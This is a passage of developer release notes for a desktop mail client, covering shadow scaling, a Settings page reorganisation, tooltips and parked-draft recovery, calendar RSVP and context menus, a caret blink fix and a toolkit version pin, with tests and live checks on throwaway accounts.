SHADOW_SCALE and `--shadow-scale` together. TOOLKIT (K-shadow): when the toolkit gets its global shadow scale, set it to 0.7 and drop the local overrides (`elevation::tip`, the dialog and menu handling).

Toasts, the Form dropdown, the window shadow, the command palette and the DATE PICKERS (event editor start/end, custom repeat Until, task panel due date: `datepicker::draw_popup` -> `flyout::draw_card` -> `p.shadow(.., 1.0)`) are still at full strength (toolkit; the app cannot reach them; toolkit ask: a shadow strength on `flyout::draw_card`, or the global scale). Mock rule (tokens.css): a mock shows what the app draws, so toolkit-drawn surfaces use the unscaled `--shadow-toolkit`/`--shadow-toolkit-dialog` (toast, palette). Rev5: a TextArea menu that opens unplaced asks for one more frame (`elevation::take_area_menu_unplaced`, Shell::draw) so its shadow shows from the second frame, not only after a hover; a flipped-above TextArea menu's shadow is guessed below the click, so it is 6 px low for practically every flipped menu (a right-click low in the composer body or contact notes); it waits on the TextArea menu accessor. The second frame is requested with `cx.anim().wake_at(now)` plus `cx.animating`, since `animating` alone schedules nothing on an idle window (not yet checked in the app with `rclick`). Evidence: before/after pairs exist for the app's shadows except tooltips, HIGH pickers, status pills, Settings, contact notes and the calendar popover; the mock change was checked by value only. Not covered here: the owner's 'I need to see the motion in the app' (menus/tips/Form animation via draw_in_animated, draw_presence, motion::Fx); it needs the owner's meaning and its own lane.

Toasts: drawn by the toolkit (`overlay::toast_stack`, `Painter::shadow_under_frame(.., 1.0)`), no strength, so they stay at the old full strength (100%, not 70%) and the mock's `--shadow-toast` says so. Tips are drawn locally at the mid step (`elevation::tip`). The window's own drop shadow (shadow.rs PEAK_ACTIVE .35) is also the toolkit's. Toolkit ask: a shadow strength on `Bubble`/`Toast` and `shadow::render`, or the global shadow scale (set to 0.7). shell-dialog-confirm probes B3 fail the same before and after (not this lane). Before/after crops: review/img/v27-shadows/.

## v28-settings: Settings rows that tell the truth, fewer pages (v28-settings, 2026-12-02)

From the fable design review (report 2.2, 2.7, 3.1, 3.2) and its row list.

- Pages (`settings::PAGES`, a page is a list of parts; a part is one source of rows, a schema tab or a page mdmail builds, all of it or some of its sections): 23 pages became 15, 14 in the demo (AI Assistant needs the keystore). Top: Account & addresses (account, your addresses, multiple accounts as the mockup has them), General (times, starting and closing, default mail app), Appearance, Accessibility, Notifications, Privacy & security (password and sign-in from the server, remote content, outside senders, sender pictures, phishing, read receipts, spam score). Mail: Reading (message list, opening, display, attachments, deleting and archiving, search), Composing (writing, replying, signatures, before sending, templates), Rules & out of office (vacation and filters), Folders (folders and recovering deleted items). Apps: Calendar (views, working days, invitations/birthdays/tasks, your calendars), Contacts (list, import/export, address books), Files, AI Assistant. Pinned: About & backup (settings sync, backup, fix problems, updates, Stalwart admin with the keystore only, version). The old ids still open their page (`page_def` aliases: vacation, filters, organize, security, desktop, about...), so links, the automation and probes keep working. Sections are rebuilt per source (`layout`/`regroup`; a row a layout does not name keeps its heading, nothing is lost). Server-backed parts are each read (`load_parts`, one after the other on the write queue; the first failure is the page's error) and after a write all of the page's parts are read again.
- One home per setting (`HOME`): Text size on Appearance, the plain text font on Reading, Confirm before sending on Composing, Confirm before deleting/archiving on Reading > Deleting & archiving, Show messages as on Reading (it replaces "Show email content with", which stored a value nothing read). Signatures are edited with their address on Account & addresses; Composing has an "Edit signatures" button that opens it (the three "Signature for robin@example.com" rows are gone). "Underline misspelled words" (spellCheck, read by the spell checker) was never shown (it hung off the not-applicable proofreading row); it is on Composing > Writing now. A test fails when a key is on two pages.
- Defaults, one source (`ROW_DEFAULTS`, `default_bool`, `Settings::flag`): Group by date shows On like the list (the list reads `flag`); Limit visible hours shows Off like the calendar. A test reads every `bool("key", lit)` / `bool_pref` / `get_bool` in src and fails when the literal is not what the row shows on a fresh profile.
- Rows that did nothing: Inbox type works in every layout (`settings::inbox_type`: chosen, else unread-first for a profile that picked Bulwark's Mountain View layout, else the plain Inbox), "Unread messages shown" only shows with Unread first, and a change lists the open folder again; Interface layout (its one effect) is gone. Show toolbar labels labels every toolbar button that has room, in one order (Reply, Move, Archive, Delete, Forward, Reply all, Tag, Spam, Unread, Star), in a conversation as in a single message; at the default width that is Reply and Move, as the mockup. Density is "Message list density" (applying it to contacts, files and the agenda would have touched the other lanes' files; left). Notification duration now sets how long a toast stays (0: until closed; a problem at least 12 s). Hidden with the reason in `NOT_APPLICABLE`: Visual alerts, Focus outline, Large targets, Actions button on each message (read by nothing). Copy that promised more: Text size (messages only), the spacing rows, contrast, underline links, colour-blind colours, unread counts, plain text only, replies under the message.
- Empty and offline states: a server part without a server (the demo, signed out) shows a heading with a line saying where the data lives (`server_settings::offline_note`), never "Loading…"; a failed out-of-office read no longer leaves "Loading…" under the error. The demo has the mockups' folders, the demo calendars and address books on Folders, Calendar and Contacts. "Nothing to recover", "No rules yet" and "No templates yet" are the section's line, not a bold row. The ten-field New template form opens from a "New template" button (Cancel closes it).
- Search: matches the new pages, and a page whose name matches is listed even when its rows come from the server ("out of office").
- Mockups: the six settings mockups' nav, titles and subtitles follow the new pages; the security probes open `privacy`. Automation: `settings scroll DY`.
- Tests: `settings_wiring_tests` (defaults readers, group by date persisted and reloaded, inbox type, one page per key, no near-empty page or "Loading…" in the demo, aliases and search). Full suite 1655 passed; release build 0 warnings; mockshot: the 26 settings, mail-3pane, mail-reader and mail-thread screens pass after the appearance and notifications probes moved to the new order (theme first, Notifications the fifth page). Screenshots of every page, light and dark: `../review/img/v28-settings/`.
- Not done / toolkit: the toolkit Form has no note or empty-state row (a section's line stands in), no disabled row (dependent rows are hidden instead), no read-only value row (values still draw as buttons, review 2.9); Settings row spacing, heading insets, segments and dropdown widths are left for the pending K-set. Density across Contacts, Files and the agenda, and scaling the app's own text with Text size, are not built.

### v28-settings review fixes (fix-first)

- Notification duration 0 ("Until I close them"): a toast with no end time has its close button (`status_toast_of(.., closable)`, closable for a problem or no end time), and when a new status line replaces it the old one goes (`Toasts::status_changed`, `endless`); test: Saving… then Saved. leaves one closable toast.
- A Bulwark settings import no longer turns the unread-first Inbox on: `settings::migrate_inbox_type` (in the import's non-mdmail branch, beside the sound and address-book migrations) drops `mvInboxType` unless `interfaceLayout` is "mountain-view" or the key is in `explicitSettings`; mdmail's own export keeps it. Tests 1657, release build 0 warnings.
- An error toast with no end time (duration 0) is not hidden by the next status line: it stays until closed (only an ordinary toast with no end time gives way); in the same test.

## v28-ui-help: tooltips, the shortcuts sheet, drafts that no longer lock the app (2026-12-02)

From the design review (`barbican-wt/review/fable/report.md` 1.2, 1.3, 2.1, 2.3).

- Tooltips (`src/ui/tips.rs`, `src/ui/window/tips.rs`): one rule for every icon-only control: the name, then the key greyed ("Archive  E"), after a 400 ms rest (`tips::DELAY`; a neighbour's shows at once while one is up), and on the control the keyboard lands on (F6/Tab with the focus ring: rail, folded strip, composer parts, list head). Timing is the toolkit's `tooltip::Tooltip` (hover_at, press blocks, key/wheel hide), woken by `Timer::Tip`; drawn last over the content and toasts, never while a menu, dialog or popup is open. Keys come from the shortcuts sheet's own rows (`shortcuts::tip_key` / `sheet_keys` / `keycap`): `tips::Cmd` names the sheet row of each command and a test holds every `Cmd` to a row with a key; another test checks the palette's hints are keys of the same rows. Single keys drop out of tips while Single-key shortcuts are off. Covered: reader toolbar (all tools; Star says Remove star, Spam says Not spam by state), rail (beside; Ctrl+1..4), caption buttons, search clear, list head (Refresh, selection bar actions with keys), folded strip and Compose/fold, composer footer (attach, Files, priority with its value, discard, schedule, Send Ctrl+Enter), its close/pop-out/chip/attachment/find buttons, toast close, calendar head and mini month and details buttons, contacts sort/more/star/copy/remove buttons, Files sort/grid/list/details and narrow toolbar buttons, the composer's Files picker, the draft dock. The four ad-hoc tips (strip, list head, quote pill, Unsubscribe) moved into the one system.
- Shortcuts sheet (`window/overlays.rs`): every row is measured; as many alternatives as fit stay beside the label, the rest wrap onto right-aligned lines starting with "or", a label wider than its column wraps, nothing is elided (`plan_row`, unit tested). Columns follow the card's width (3 down to 1, at least 236 px), the card widens with the window (860 to 1040), the tabs drop under the title when they would hit the filter field. Checked on all four tabs, light and dark, 760x520, 1280x800, 1600x1000.
- Drafts no longer lock the app (`src/parked.rs` rules, `window/dock.rs`): a press on the list, folders or search under an inline reply, the folders or search beside the full composer, Compose / Ctrl+N, another reply or forward, opening a draft, and undo send now PARK the open composer instead of refusing: the whole `Composer` (fields, chips, priority, tags, quote, body) moves into a slot with `compose::snapshot()` and the editor doc, a save to the server starts (or the autosave in flight is routed to the slot: `park_route` in `saved`), and a chip at the foot of the mail view (40 px dock, `frame` takes it off the panes) brings it back exactly as it was, under its message again when that message is in the list (else full), parking whatever is open then. Never lose text: a slot leaves the dock only when the server holds its content (close while saving waits; a failed save keeps the chip with "Not saved" and saves again on close or quit); quitting waits for every slot; an unedited composer (nothing typed, no draft) is closed as Close would. A draft opened from Drafts that is already parked resumes its slot. Ctrl+1..4, Ctrl+K (palette) and Ctrl+N work from the composer (`shortcuts::resolve` Place::Composer). An account switch or sign-out waits while a slot is unsaved.
- Toasts never cover Send (`toast_page`): the stack is centred over the pane being looked at (reader in Mail, content elsewhere) and stands above the composer footer and the dock (`toast_bottom`, unit tested).
- Automation: `shell` reports `tip`, `parked` and `composer`.
- Screens: `review/img/v28-ui-help/` (sheet-*-{760,1280,1600}-{dark,light}, tips-strip-{dark,light}, tips-screens-dark, tip-*, inline-reply-toast-dark, parked-dock-{dark,light}, parked-toast-light, compose-with-dock-dark, resumed-reply-dark, ctrl2-calendar-dark, mockshot-mail-shortcuts-composite). mockshot mail-shortcuts: app 3/3 (S2.card-w fails on the mock, as before).
- Not verified: live Stalwart (parking saves were exercised in the demo only); real pointer hover timing (driven by automation); keyboard tips inside the Calendar/Contacts/Files pages (their own focus is not mapped); a forced session loss (sign-in needed, push rejected) still drops unsaved parked slots like the open composer. Toolkit ask: none needed (Tooltip and toast placement were enough); nice to have: `Bubble::tip` with a second, muted run for the key.

Review round (Opus, fix-first), same lane:
- Uploads and parking: uploads are counted per composer generation (`Dock::upload_started`); a late upload goes to the open composer if it is still that draft, else to the parked slot that holds it (`attachments_landed`: added to its `compose::Snapshot` and `out`, key moved with `parked::rekey`, saved again; a save in flight is followed by one with the file). A resume records old -> new generation (`parked::resolve_gen`), so a file follows its draft through park/resume. A blank composer with a file still uploading is not parked ("Wait for the attachments to finish uploading."). Files picker attachments take the same route.
- Quit: `parked::quit_plan` (Exit / WaitParked{close_blank} / WaitBusy / SaveOpen) and `quit_ready`; a blank composer open at quit is closed at once; a landing parked save never reopens a composer while quitting (`next_after_save`), and a chip click during a quit does nothing. Tests: reply parked + Ctrl+N + quit; chip clicked while saving + quit. Demo: reply parked, Ctrl+N, tray quit exits at once.
- Identities: a slot keeps the pending `ReplyFrom`; resume reads the identities again when the restored list is empty (live and demo); a chosen From stays (the demo branch now respects `from_chosen` too).
- Account switch / sign-out (`switch_blocked`): failed or unsaved slots are saved again; an immediate failure says "A draft could not be saved: open its chip to keep or discard it."; a later answer updates the status ("Drafts saved: you can switch accounts or sign out now.").
- Draft recovery (`src/recovery.rs`): `<profile config>/recovery/drafts.json`, written whole (`settings::write_file`), never outside the profile, nothing logged. The open composer is written on the autosave tick when its content changed and the server lacks it (`recovery_tick`), and removed once autosave reaches the server, on send, discard or close (`composer_gone`); a parked slot is written while not Saved and removed when its save lands. On a session start (`switch_demo`, `session_up`) what is left for the account is offered at the dock: "N unsaved drafts recovered  [Restore] [Discard]"; Restore builds parked slots (`compose::set_recovered`, a Composer from the entry) and saves them, Discard deletes. An explicit sign-out forgets the account's entries; a forced sign-in or crash keeps them. Checked in the demo: typed, killed my instance by its port within the 2 s autosave window, restarted: offered, restored, saved, store emptied, text back on resume.
- Keyboard tooltips in pages: a `Fid::PageTools` stop before the Calendar/Contacts/Files page stop walks the page's icon buttons (`tip_targets`, reading order) with the arrows/Home/End, Enter/Space presses one; the focus ring and the tip follow. Checked in Calendar and Files.
- Shots: recovery-offer-{dark,light}, recovery-restored-dark, recovery-resumed-dark, pagetools-cal-{0,2}-dark, pagetools-files-light, pagetools-files-enter-light.
- Not verified: live Stalwart (parking, late uploads, recovery saves ran in the demo); a slow parked save during a quit (covered by the pure tests only); a recovered draft's From is matched by its index in the identity list, not by address.

Recheck round (Opus), same lane:
- From by identity, not by place: the composer keeps the chosen identity's id and address (`from_id`, `from_addr`: set when the user picks one, on undo send, when parked, from a recovered entry with its new `fromId`). When the identities are read again (`keep_chosen_from`, live and demo) it is found by id, else by address (`compose::chosen_identity`); when neither is there the choice is let go, the reply's pick applies and the From row says "<address> is no longer one of your sending addresses" (`from_note`). Tests: an identity inserted before it, one removed, two identities on one address.
- Found live and fixed (pre-existing): `jmap::pick_identity_for` chose by email, so of "Alice Test" and "Alice Sales" (one address) the first always won, on drafts and sends (stalwart-test-bugs #1). `Outgoing.identity_id` (from `compose::outgoing`, recovered entries) now picks the chosen identity while it still has that address (`choose_identity_by`, tested).
- Found live and fixed (pre-existing): typing only in the body never autosaved. `rte::set_doc` rebuilt the editor and reset its version, and the autosave's quick fingerprint (`cheap_key`) watches that version; the plain composer hands its text over through `set_doc` on every edit. The version now moves on (`a_body_only_edit_moves_the_quick_fingerprint`). The recovery store no longer waits on `worth_autosaving`'s quoted-image rule (`worth_keeping`).
- Recovery entry and a landed save: `saved()` removes the open composer's entry at once when the save carried exactly what the entry holds (`recovery_saved`, `parked::recovery_settled`, tested), so a crash right after a save cannot offer a draft already in Drafts.
- Page popups: `page_tools_key` gives the keys up while the page has its own popup (`popup_open`: Calendar editor and its pickers, questions, the head menu, the task panel's dropdown/date picker, a drag; Contacts editor, import review, delete banner, group name field; Files rename/new-folder field, delete question, move list); Enter that opens one hands the focus to the page.
- Live on the local Stalwart (alice, throwaway profile, nothing sent): a reply as Alice Sales with a 30 MB attachment parked mid-save and resumed (server draft: Alice Sales, the file); typed then killed my instance within the autosave window, restarted, Restore saved it as Alice Sales; with a third identity made the default sender (Alice Sales moved from 2nd to 3rd) the resumed composer still had Alice Sales. Cleaned up: 8 test drafts destroyed, both seed messages unread again, the extra identity deleted, the profile signed out (its stored login wiped) and its folder removed.
- Not verified: the From-row note on screen (covered by the test only: removing alice's identity would change the shared test account).

Second recheck (Opus), same lane:
- `compose::reset` keeps the whole identity list (addresses, ids, names, signatures) as `set_recovered` does, so an identity is found by id after an earlier composer closed. `recovery_restore` settles a recovered draft's From by id/address at once when a list is read; `resume` runs `keep_chosen_from` whenever the composer kept an address or id (not only when the list was empty). Test: composer opened and closed earlier this session, then Restore.
- Two identities on one address: `content_key` hashes the identity id (switching Alice Test -> Alice Sales is an edit for autosave, Close and parking); a reopened draft takes the identity whose name and address both match its From (`resolve_reply_identity`), else the first with the address as before. Tests for both. Side fix: `identities_loaded` judges "unedited" before it fills the list and rebases autosave after settling the identity, so an unchanged reopened draft is not saved again.
- Live on the local Stalwart (alice, throwaway profile, nothing sent): reply as Alice Sales, Close, reopened from Drafts: From Alice Sales (Alice Test is first on the address), and reopened unchanged it stays the same draft. Crash with Alice Sales, a third identity made the default sender, a composer opened and closed, then Restore: the server draft is Alice Sales and the resumed composer has Alice Sales at its new place (3rd). Cleaned up: test drafts destroyed, both seeds unread, the extra identity deleted, the profile signed out and removed; Sent unchanged (8).
- Third recheck: a copy saved before the identities came (a reply parked or autosaved early: no From, the server picked its first identity) is marked on the composer (`saved_without_from`, set by `compose_save` and `park_save`); when the list arrives and settles the From, autosave is rebased only if that copy already had a From (`compose::settle_after_identities`), else the new From stays a change and the next autosave or Close writes it. Test: `a_from_settled_after_a_from_less_save_is_still_saved`.

## v28-cal: calendar findings of the design review (v28-cal, 2026-12-02)

From `review/fable/report.md` (5 week/month polish, 2.6 Tasks, 1.6 RSVP, 1.4 right-click, 4.3 dates, 5 old crimson in `calendar.rs`).
- Overlap layout (`calendar::overlap_layout`, replaces `place_lanes`): columns only inside a group of events that overlap one another (directly or through a chain); an event that overlaps nothing keeps the whole day column; inside a group an event takes the first free column and widens into the columns to its right while nothing it overlaps stands there. Short events count by their drawn height (23 min), so two 10-minute events 15 minutes apart sit side by side. `calendar_page::lane_rect` places them (2 px gaps, the last column ends where a lone event ends).
- Head: the view switcher is always there, Tasks its fifth segment (the tick icon is gone; "Show tasks" left the More menu); in Tasks the left side shows the list's title and open count (Today and the arrows mean nothing there). Key `l` opens Tasks (`shortcuts.rs` help says d / w / m / a / l).
- RSVP in the details panel (Day view, where the details show): when the user is a guest (`calendar::my_rsvp`, organizers excluded) a block says "Are you going?" / "You are going" / "You might go" / "You are not going", three buttons Accept / Maybe / Decline (the mail banner's words; the given one filled) and a note field "Add a note for the organizer (optional)". A press writes `participants/<pid>/participationStatus` (+ `participationComment` when the note changed; an emptied note sends null) with `sendSchedulingMessages: true` (`calendar::rsvp`, through the write queue), so the server sends the iTIP REPLY as `invite.rs` does for the mail banner; the loaded copy is answered first (`rsvp_local`) so it shows at once, and the details follow every reload. The same answer with the same note sends nothing; Enter in the note sends it with the answer given. A repeating event is answered for the whole series. The user's own guest row says "(you)".
- Month and the all-day row: all-day chips take the timed blocks' tint (`mix(page, colour, .16)`) and their 3 px bar, text in the page's ink (light and dark); no more solid saturated chips. The calendar rose that reds snap to is #e5677c (was the old crimson #f0577a).
- Right-click (page-owned toolkit `Menu`, keys Up/Down/Enter/Esc and access keys): on an event (time grid, all-day row, month chip, agenda row) Open (goes to its day with the details), Edit, Duplicate (the editor on a copy: `Editor::duplicate`; one occurrence of a series does not repeat; a read-only calendar's event lands in the default calendar; a copy of someone else's meeting starts without its guests, a copy of the user's own keeps them), Accept / Maybe / Decline (radio, when invited), Move to calendar (second menu: the other writable calendars of the event's account; `calendarIds` patch, no messages), Colour (second menu: Calendar colour + 8 palette colours; JSCalendar `color`, drawn as picked, not snapped to the meaning tints, `ev_colors` on the page), Delete (asks; a series asks which). Read-only events get Open and Duplicate. On an empty hour slot or a month day: New event here / New all-day event.
- Dates (`src/cal_fmt.rs`, `DateFmt`): one formatter for the head titles, agenda headings ("Today, Wednesday 25 November" / "Friday 27 November"; en-US "Friday, November 27"), details ("Thu 26 Nov · 09:30 – 11:00", multi-day ranges), month cells ("1 Nov"), task chips ("Overdue · 23 Nov"), times with an en dash everywhere ("23–29 November 2026"). It follows General > Date format region (`dateLocale`: auto/en-GB, en-US, iso; the short forms are `settings::date_pattern`'s without the leading zero) and the time format. `calendar::when_text` is gone; `agenda_rows`, `tasks_view`, `due_label` take the formatter.
- Automation: `cal ctx ID|X Y` (opens the menu, answers its rows), `cal ctxpick LABEL`, `cal ctxclose`, `cal rsvp ID accepted|tentative|declined [note]`, `cal dup ID`.
- Tests: overlap layout (lone events, groups, widening, chains, input order, short events), `lane_rect`, RSVP update/note/my_rsvp, the page's answer logic (changed note only, Enter, cleared note), event menu rows (invited, read-only), menu rows to acts (second menus, Open), Tasks key and segments, `Editor::duplicate`, the formatter (three regions, week ranges, details' when).
- Probes: added `CAL.lone-event-full` (week, both themes), `CAL.allday-tint` (month), `CAL.tasks-seg` (tasks), `CAL.rsvp-accepted` (day, with a `cal rsvp` step). The mocks predate the review for the last three (solid all-day chips, no switcher in Tasks, no answer row): their mock side looks at an empty cell or an accent button, so they test the app only. All calendar probes pass (see below). Screenshots: `review/img/v28-cal/` (week, month, agenda, tasks, day with the answer row before/after, event menu, colour menu, slot menu, month day menu; light and dark).
- Live (local Stalwart, alice invites bob with `sendSchedulingMessages`, bob answers with exactly the call `calendar::rsvp` makes): bob's copy arrived with an invitation mail; bob's answer (tentative, then declined, then accepted with the note cleared by null) reached alice's copy within a second each time, with a reply mail; the colour patch and its null clear worked. Finding: this Stalwart keeps `participationComment` on bob's own copy but does not carry it into alice's copy (whether the reply mail carries a COMMENT was not checked). Both accounts were cleaned (events and the test mails destroyed). The first round did not sign the GUI in; the review round below did.
- Review fixes (Opus, fix-first): a duplicate offers every writable calendar of any account (`Editor::base` list), the event's own when writable, else the default (a copy from a read-only shared calendar could not be saved); guests of a copy follow `cal_editor::user_organizes` (someone else's meeting: none) and never include the user's own addresses; answers are offered (menu, details) and sent only when the event's calendar is not a subscription and grants `mayRSVP` or writing (`calendar::may_rsvp`/`rsvp_in`; `Act::Rsvp` refuses otherwise); ISO dates keep their leading zeros; only the editor's own save closes an open editor (an answer, colour or move landing leaves it); Colour's access key is l (O was Open's; a test checks the menu's keys are unique). The answers stay "Maybe" for now (the owner may prefer Bulwark's wording).
- Live through the app (local Stalwart, `http://localhost:18090`, throwaway profiles v28live-alice/v28live-bob, Remember me off, nothing stored in Credential Manager): alice signed in on the form and created "RSVP-check-v28 planning" with bob as guest (Save and send); it reached bob's calendar. Bob signed in, clicked the event, pressed Accept, typed a note and pressed Enter, then chose Maybe from the right-click menu: alice's copy read back bob = tentative (the note stays on bob's copy only, as found before). Bob duplicated the event from the menu (the copy had no guests and no answer rows) and saved it, moved the copy to a second calendar and gave it Purple from the menu: the server held it in that calendar with color #a855f7. Afterwards both accounts' test events and mails and bob's temporary calendar were deleted. Shots: `review/img/v28-cal/live/`.
- Not done: details panel in Week/Month (the review's RSVP shot is the Day view; the right-click menu answers in every view); a per-occurrence RSVP for a series; drag to resize.
- Toolkit asks: a one-line menu row with a colour swatch lead (the colour and calendar menus use two-line `Lead::Round` rows with an empty second line); a cascading submenu that can be opened from a page-owned `Menu` without a host (the second menus open in place instead).
- v28-try merge: the view segments have tips with their keys from the sheet row (`tips::Cmd::CalView`, "Tasks  L"); the right-click menu counts as a page popup (`popup_open`) and hides the page tips.

## v29-caret: a text-high caret that blinks (v29-caret, 2026-12-02)

Owner bug: in the composer's message the caret was nearly the whole line tall and never blinked.
- Cause, height (mdmail): the body is the toolkit's `TextArea` with `line_height(1.6)` at 14 px; the toolkit draws a text area's caret as tall as its line, leading and all (22.4 px for 13 px of ink). The toolkit's single-line field draws 1.25em, and mdedit draws its own caret, so neither shows it.
- Cause, blink (mdmail): every box mdmail draws itself (composer rows, find bar and body, calendar editor, task panel, RSVP note, contacts search/name/group/editor, files, settings form and search, the shortcuts filter) passed `caret_on = focused`, so the caret was steady. Only the search box, its panel, sign-in and folder rename asked the toolkit's blink.
- `ui/caret.rs`: one blink for the window on the toolkit animator (`Animator::blink`, the system's blink time, 530 ms here). `caret::on(focused, rect)` gives the phase and names the box. `Shell::draw` begins it and at the end `cx.animating(region)`, so only that box is redrawn at the next toggle (twice a second, nothing while no box has the keyboard). A frame that does not reach the box (a toast's) keeps the blink. Keys, typed text, preedit and presses restart it on (`caret::restart`), so it stays solid while typing. It does not blink with reduced motion or when the system's blinking is off.
- `caret::draw_area`: draws a text area with no caret of its own and puts in the mockups' caret (`kit.css .caret`: 1 px, 1.15em, on the bottom of the text's 1.33em box in the middle of the line, whole device pixels). Used for the composer body, the calendar editor, task panel and contact notes and the settings multi-line editor. Body caret is now 16 px over 13 px of ink (was 22 px).
- The automation's background window draws the composer's caret as if it had the keyboard, as the search box already did (`focused || background` for `draw_composer`), so it shows in automation shots. The pages keep the window's own focus: drawing the whole content as focused changed the contacts list's selection (C6.row-sel-h failed against main).
- Tests: `ui::caret` (blinks twice a second and sleeps without a box, a key restarts it, a frame that misses the box keeps it, no blink without the keyboard or with reduced motion or no blink time, caret height and place at 100% and 150%).
- Verified in demo (mockups, throwaway profile, background window): crops of body, Subject and search, light and dark, before and after, and blink frames 600 ms apart (also captured with PrintWindow, so the window wakes on its own). The CPU while the body caret blinks is 0.3% of one core over 10 s. Shots: `review/img/v29-caret/`.
- Mockshot `--all`: the same 9 probes on 4 screens fail before and after (contacts-list-detail and its dark twin C6.row-sel-h, mail-shortcuts, shell-dialog-confirm B3), as on main; nothing new.
- Toolkit ask: `TextArea::caret_rect_in` (`textarea/view.rs`) returns the whole line box (`caret_place` `line.y`, `line.h`) as the caret, so any `line_height` above about 1.3 gives a caret taller than the text. It should be the text's ascent+descent around the baseline (`line.base`), as `TextField` does with 1.25em. `caret::draw_area` can go once that lands.

### v29-caret review fixes (Opus review)
- The blink runs on a named host timer (`caret::TIMER`, `Cx::timer_at` and `request_redraw` of just the caret boxes in `timer_fired`), no longer on the animator. A focused box named `cx.animating` every frame, so the host repainted only those boxes on animator frames, and toasts (slide, fade, spinner) and any other motion that names no region stalled. The search box, its panel, sign-in and folder rename (they asked the toolkit's `blink_caret` with `cx.animating`, the same stall before this lane) now use the same clock, and no caret names an animator region.
- Boxes are clipped to the window (the task panel's fields also to the panel's body), and a box that cannot be seen schedules nothing. Several boxes stay several rectangles. The settings form names only its focused text row.
- Gating: Settings carets only with `Fid::Settings` (the list's find box, the form, the multi-line editor, which also hides its selection without the keyboard); the form shows no caret while the find box has the keyboard; the calendar RSVP note only with `Fid::Calendar`; the composer shows none under the Files picker. The command palette's query box blinks (`caret::on` on its field rect).
- The automation's background window has a steady caret (no blink time: steady screenshots, no wake-ups). `caret-blink on|off` turns the blink on there for checks.
- Pre-existing: the composer added the body's origin to the text area's caret, which is already in window coordinates, so the IME candidate window and the "@" list were offset (`composer.rs`, `caret_abs`).
- Checked after merging main (v29-list): with the body caret blinking, a toast slides in and fades out with nothing left behind, and the undo-send spinner turns (16 distinct frames in 16), all captured from outside the app (PrintWindow). Idle CPU with a focused caret is 0.16% of one core over 10 s (steady or blinking). Mockshot `--all` against a main build: the same failures as main (shell-dialog-confirm B3 only), contacts-list-detail C6 passes again (a one-off timeout in compose-inline-light and a port left held for contacts-list-detail passed on three reruns). Shots: `review/img/v29-caret/toast-in-out-with-body-caret-dark.png`, `spinner-with-body-caret-dark.png`.

## v29-pin: toolkit pin to markdown-shared-rs main 078d097 (v29-pin, 2026-12-02)

Pin f70174e -> 078d097bc887366a703707976a5733f587358209 (main: #169 focus G, #170 InfoBar F and the Info tone, #171 pty, #177 K-set, K-mail, K-files, K-shadow). No API break: the pin alone built with no change and no warning.

- K-shadow: `elevation::install()` sets `gfx::set_shadow_scale(SHADOW_SCALE)` (0.7) in `ui::run`, so the shadows the toolkit draws (toasts, the palette, the Settings dropdown, date pickers, its tips, a client-drawn window shadow) are scaled too. `menu_look()`'s `shadow_strength` is now `MENU` (1): with the global scale on top it would have been 0.49. The local casts stay (`elevation::cast` draws its boxes with `rbox_a`, which the global scale does not reach, so nothing is scaled twice): measured in a throwaway test, the toolkit's own `shadow_with` at scale 0.7 comes out at 50% of the old darkness in light (each box's alpha 2/256 truncates to 1/256) and 73-100% in dark (bg 46 / 32-40), where the local share-of-boxes is 70% on both. So `elevation::tip`, `dialog_card`, the window menu, `draw_field_menu` and `draw_area_menu` are not workarounds of a missing knob but of the toolkit's rounding; dropping them would make light shadows weaker and dark ones stronger. Mock tokens: `--shadow-toast` / `--shadow-toolkit-dialog` (tokens.css and the skins) take `--shadow-scale` too, with a note that the app's toolkit surfaces come out near 50% light / 75-100% dark.
- K-set on the Settings page (`settings_page::form_style`): one-line rows 39 (`row_pad_y` 5.5, the mock's switch rows), help rows 54 (`row_pad_y_help` 10; the mock's help rows are 54, 55 with a dropdown), dropdowns 200 wide (`dropdown_width`) in --field / --line (`dropdown_colours`), the segmented track in --popup / --popup-line (`segment_track`), layout preview label 17 (`layout_label_h`, the mock's 34 px label area), Message list density forced to four segments (`show_as_segments`, as the mock's Density), the Search settings field with the quiet edge (`with_quiet_edge`). The colours are set from the palette in `draw_page` each frame (`set_style`, colours only, no new layout). `describe_action` gives action rows their help line, which the toolkit used to drop: a multi-line row's preview ("Edit..."), a read-only value's and a button's description. Heading inset left at 0: the headings already start where the mock's do (x 313 both).
- K-mail: the tag flyout's and the tag colour menu's dots are the toolkit's `inline_lead(Lead::Dot(c), 9)` (`tags::dot_rgb`, `tags::DOT_PX`); `paint_tag_dots` / `paint_colour_dots`, which painted over a ring icon after the menu was drawn, are gone (same pixels: mail-tag probes pass, before/after identical). The composer's split Send is `button::draw_corners` with `Corners::LEFT` / `RIGHT` (the 12 px bleed-and-clip is gone; same shape).
- K-files: the Files table head is `draw_header_styled` with `HeaderEdges::Full` and `SortMark::Chevron` (kit `.thead`: column lines the head's height, `ic-up s12`).
- TextArea undo (task 2): checked in the app (demo, background window, automation keys): the composer body and a contact's notes take Ctrl+Z, Ctrl+Y and Ctrl+Shift+Z themselves (typed text undone, redone both ways). `chord_key` passes Ctrl+Z/Y (Mail's `Undo` is not one of its actions) and the views route events to their TextArea before `Shell::key`, so the mail undo (`undoing::ctrl_z`) only sees a Ctrl+Z the area did not take (nothing left to undo: then a held send is undone, as before). The Settings multi-line editor has the same routing (`settings_event` sends to `l.area.on_event` first) but could not be opened in the demo (its rows are server-backed): by code only. No routing change; the comment on `mail_undo_here` says so now.
- Left, with reasons: identity rows keep the page's own Edit / overflow / Primary drawing: `show_with_controls`' overflow menu takes plain words only, and the address menu has icons, a danger Delete that can be disabled (server-kept addresses) and a click-again arm. The Files details facts stay local (`PropGrid` cannot tint the Location value as a link). The tag flyout's filter (mock `Tag as...`, `Menu::with_filter`) is new behaviour, not a local equivalent: not built. The 72 px dialog footer is not needed (the mocks' footers are 71). The Toolbar position row is segments where the mock has a dropdown (no knob to force a dropdown). Reader banners (spam verdict, remote images) now put their buttons on a row under multi-line text (InfoBar F `inline_actions`): left until toolkit K-ib.
- Toolkit asks: (1) K-shadow linear: apply the scale to the share of boxes (or blend with fractional alpha) so 0.7 is 70% on light and dark, then mdmail's local casts can go; (2) `RowControls::more` taking `menu::Item`s (icon, danger, enabled) or reporting the overflow press with its rect so the app opens its own menu; (3) a value tint (link colour) on a `PropGrid` row; (4) `Form::show_as_dropdown(id)` (the inverse of `show_as_segments`); (5) per-row pad for a help row with a dropdown (55 vs 54); (6) still open from v27: a menu accessor on `TextArea`.
